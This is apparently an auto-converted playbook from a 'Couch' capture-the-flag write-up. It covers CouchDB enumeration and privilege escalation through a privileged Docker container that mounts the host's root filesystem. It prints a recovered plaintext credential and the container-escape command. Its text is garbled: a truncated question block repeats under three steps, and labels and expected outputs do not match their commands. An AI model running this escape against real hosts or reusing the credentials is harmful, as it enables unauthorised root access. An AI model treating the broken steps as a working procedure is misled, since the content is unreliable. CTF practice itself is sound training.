---
id: challenge-couch-3ce238
name: Couch
description: found secret, _stats, _logs, _utils and more with status 200 curl -X GET http://127.0.0.1:5984/_all_dbs ==found in {target_ip}:5984/_utils/docs/intro/tour.html== http://{target_ip}:5984/_utils/document.html?secret/a1320dd69fb4570d0a3d26df4e000be7 -> atena:t4qfzcc4qN##
category: web
triggers: [couch, general, unknown]
tools: [feroxbuster, dirb, curl, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-719254e37886
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Couch

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-719254e37886.json` (`TECH-69D7203510997507`)
**Source validation:** `imported`

## When to use

- Couch
- general
- Unknown

## Steps

### 1. feroxbuster

found secret, _stats, _logs, _utils and more with status 200 curl -X GET http://127.0.0.1:5984/_all_dbs ==found in {target_ip}:5984/_utils/docs/intro/tour.html== http://{target_ip}:5984/_utils/document.html?secret/a1320dd69fb4570d0a3d26df4e000be7 -> atena:t4qfzcc4qN##

```bash
feroxbuster --url http://{target_ip}:5984/ -w /usr/share/wordlists/dirb/common.txt -t 60 -C 404,403
```

### 2. history

docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine

```bash
cat ~/.bash_history
```

**Expected:** netstat -antup

### 3. priv esc

There is docker running in this host. Lets run the docker docker Scan the machine. How many ports are open?*2* What is the database management system installed on the server?*CouchDB* What port is the database management system running on?*5984* What is the version of the management system installed on the server?*1.6.1* What is the path for the web administration tool for this database management system?*_utils* What is the path to list all databases in the web browser of the database managemen

```bash
docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine
```

### 4. priv esc (command 2)

There is docker running in this host. Lets run the docker docker Scan the machine. How many ports are open?*2* What is the database management system installed on the server?*CouchDB* What port is the database management system running on?*5984* What is the version of the management system installed on the server?*1.6.1* What is the path for the web administration tool for this database management system?*_utils* What is the path to list all databases in the web browser of the database managemen

```bash
find . -name root.txt 2>/dev/null
```

### 5. priv esc (command 3)

There is docker running in this host. Lets run the docker docker Scan the machine. How many ports are open?*2* What is the database management system installed on the server?*CouchDB* What port is the database management system running on?*5984* What is the version of the management system installed on the server?*1.6.1* What is the path for the web administration tool for this database management system?*_utils* What is the path to list all databases in the web browser of the database managemen

```bash
cat mnt/root/root.txt
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
